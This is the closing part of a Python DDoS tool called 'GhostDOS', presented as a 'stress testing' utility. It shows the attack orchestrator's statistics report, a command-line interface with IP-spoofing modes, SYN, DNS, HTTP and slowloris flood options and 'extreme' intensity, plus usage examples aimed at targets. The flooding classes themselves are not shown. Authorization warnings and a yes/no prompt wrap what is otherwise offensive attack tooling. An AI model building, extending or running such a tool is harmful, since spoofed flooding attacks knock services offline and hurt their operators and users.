            'bytes_sent': 0,
            'duration': time.time() - self.stats['start_time']
        }
        
        attack_types = Counter()
        
        for future, attack in futures:
            try:
                stats = attack.get_stats()
                total_stats['packets_sent'] += stats['packets_sent']
                total_stats['bytes_sent'] += stats['bytes_sent']
                
                attack_type = attack.__class__.__name__
                attack_types[attack_type] += 1
                
            except:
                pass
        
        # Save report
        report = {
            'target': self.target,
            'timestamp': datetime.now().isoformat(),
            'duration_seconds': self.duration,
            'intensity': self.intensity,
            'total_packets': total_stats['packets_sent'],
            'total_bytes': total_stats['bytes_sent'],
            'packets_per_second': total_stats['packets_sent'] / total_stats['duration'] if total_stats['duration'] > 0 else 0,
            'bytes_per_second': total_stats['bytes_sent'] / total_stats['duration'] if total_stats['duration'] > 0 else 0,
            'attack_distribution': dict(attack_types),
            'spoofing_mode': GhostConfig.DEFAULT_SPOOF_MODE
        }
        
        # Save to file
        timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
        report_file = GhostConfig.REPORT_DIR / f"attack_{timestamp}.json"
        
        with open(report_file, 'w') as f:
            json.dump(report, f, indent=2)
        
        # Print summary
        self.logger.info("\n" + "="*60)
        self.logger.info("ATTACK COMPLETE - FINAL STATISTICS")
        self.logger.info("="*60)
        self.logger.info(f"Target: {self.target}")
        self.logger.info(f"Duration: {self.duration} seconds")
        self.logger.info(f"Total Packets: {total_stats['packets_sent']:,}")
        self.logger.info(f"Total Data: {total_stats['bytes_sent']/1024/1024:.2f} MB")
        self.logger.info(f"Average PPS: {report['packets_per_second']:.1f}")
        self.logger.info(f"Average BPS: {report['bytes_per_second']/1024/1024:.2f} MB/s")
        self.logger.info(f"Attack Types: {', '.join([f'{k}: {v}' for k, v in attack_types.items()])}")
        self.logger.info(f"Report saved to: {report_file}")
        self.logger.info("="*60)

# ============================================
# COMMAND LINE INTERFACE
# ============================================
def print_banner():
    """Print GhostDOS banner"""
    banner = """
 ██████╗ ██╗  ██╗ ██████╗ ███████╗████████╗██████╗  ██████╗ ███████╗
██╔════╝ ██║  ██║██╔═══██╗██╔════╝╚══██╔══╝██╔══██╗██╔═══██╗██╔════╝
██║  ███╗███████║██║   ██║███████╗   ██║   ██║  ██║██║   ██║███████╗
██║   ██║██╔══██║██║   ██║╚════██║   ██║   ██║  ██║██║   ██║╚════██║
╚██████╔╝██║  ██║╚██████╔╝███████║   ██║   ██████╔╝╚██████╔╝███████║
 ╚═════╝ ╚═╝  ╚═╝ ╚═════╝ ╚══════╝   ╚═╝   ╚═════╝  ╚═════╝ ╚══════╝
 
GhostDOS v2.0 | Advanced DDoS Stress Testing Tool
For Authorized Security Testing Only
    """
    print(banner)

def main():
    """Main entry point"""
    print_banner()
    
    # Initialize directories
    GhostConfig.init_directories()
    
    # Parse arguments
    parser = argparse.ArgumentParser(
        description='GhostDOS - Advanced DDoS Stress Testing Tool',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog='''
Examples:
  sudo python3 ghostdos.py --target example.com:80 --duration 60 --intensity medium
  sudo python3 ghostdos.py --target https://target.com --duration 300 --intensity high
  sudo python3 ghostdos.py --target 192.168.1.100:443 --duration 120 --spoof geographic
  
Warning: Use only on systems you own or have explicit permission to test.
Unauthorized use may violate laws and regulations.
        '''
    )
    
    parser.add_argument('--target', '-t', required=True,
                       help='Target (IP:port, domain:port, or URL)')
    parser.add_argument('--duration', '-d', type=int, default=60,
                       help='Attack duration in seconds (default: 60)')
    parser.add_argument('--intensity', '-i', 
                       choices=['low', 'medium', 'high', 'extreme'],
                       default='medium',
                       help='Attack intensity level (default: medium)')
    parser.add_argument('--spoof', '-s',
                       choices=GhostConfig.SPOOFING_MODES,
                       default=GhostConfig.DEFAULT_SPOOF_MODE,
                       help=f'Spoofing mode (default: {GhostConfig.DEFAULT_SPOOF_MODE})')
    parser.add_argument('--protocol', '-p',
                       choices=['mixed', 'http', 'syn', 'dns', 'slowloris'],
                       default='mixed',
                       help='Attack protocol (default: mixed)')
    parser.add_argument('--threads', type=int,
                       help='Override thread count (auto-set by intensity)')
    parser.add_argument('--verbose', '-v', action='store_true',
                       help='Verbose output')
    parser.add_argument('--dry-run', action='store_true',
                       help='Simulate without sending packets')
    
    args = parser.parse_args()
    
    # Setup logging
    logger = setup_logging(args.verbose)
    
    # Warning message
    logger.warning("=" * 70)
    logger.warning("GHOSTDOS - FOR AUTHORIZED TESTING ONLY")
    logger.warning("=" * 70)
    logger.warning("By using this tool, you confirm:")
    logger.warning("1. You own the target system OR have explicit written permission")
    logger.warning("2. You understand local laws and regulations")
    logger.warning("3. You accept full responsibility for your actions")
    logger.warning("=" * 70)
    
    if args.dry_run:
        logger.info("DRY RUN MODE - No packets will be sent")
    
    # Update config
    GhostConfig.DEFAULT_SPOOF_MODE = args.spoof
    
    if args.threads:
        GhostConfig.MAX_CONCURRENT_THREADS = args.threads
    
    # Start attack
    try:
        orchestrator = AttackOrchestrator(
            target=args.target,
            duration=args.duration,
            intensity=args.intensity,
            logger=logger
        )
        
        orchestrator.execute_mixed_attack()
        
    except KeyboardInterrupt:
        logger.info("\nAttack stopped by user")
    except Exception as e:
        logger.error(f"Fatal error: {e}")
        import traceback
        traceback.print_exc()
        sys.exit(1)

# ============================================
# ETHICAL USE WARNING
# ============================================
def display_ethics_warning():
    """Display ethical use warning"""
    warning = """
╔═══════════════════════════════════════════════════════════════╗
║                     ETHICAL USE WARNING                       ║
╠═══════════════════════════════════════════════════════════════╣
║                                                               ║
║  GHOSTDOS IS FOR LEGAL, AUTHORIZED SECURITY TESTING ONLY     ║
║                                                               ║
║  ACCEPTABLE USE CASES:                                        ║
║    • Testing your own systems/networks                        ║
║    • Authorized penetration testing engagements               ║
║    • Security research in controlled labs                     ║
║    • Educational purposes (with permission)                   ║
║                                                               ║
║  UNACCEPTABLE USE CASES:                                      ║
║    • Attacking systems without permission                     ║
║    • Disrupting services/websites                             ║
║    • Malicious activities                                     ║
║    • Violating laws/regulations                               ║
║                                                               ║
║  BY USING THIS TOOL, YOU ACCEPT FULL RESPONSIBILITY FOR      ║
║  YOUR ACTIONS AND ANY CONSEQUENCES THAT MAY RESULT.          ║
║                                                               ║
╚═══════════════════════════════════════════════════════════════╝
    """
    print(warning)

# ============================================
# ENTRY POINT
# ============================================
if __name__ == "__main__":
    # Check for root privileges (required for raw sockets)
    if os.geteuid() != 0:
        print("[!] GhostDOS requires root privileges for raw socket operations")
        print("[!] Run with: sudo python3 ghostdos.py [options]")
        sys.exit(1)
    
    # Display ethics warning
    display_ethics_warning()
    
    # Ask for confirmation
    response = input("\nDo you have authorization to test the target? (yes/NO): ")
    if response.lower() != 'yes':
        print("Operation cancelled.")
        sys.exit(0)
    
    # Run main
    main()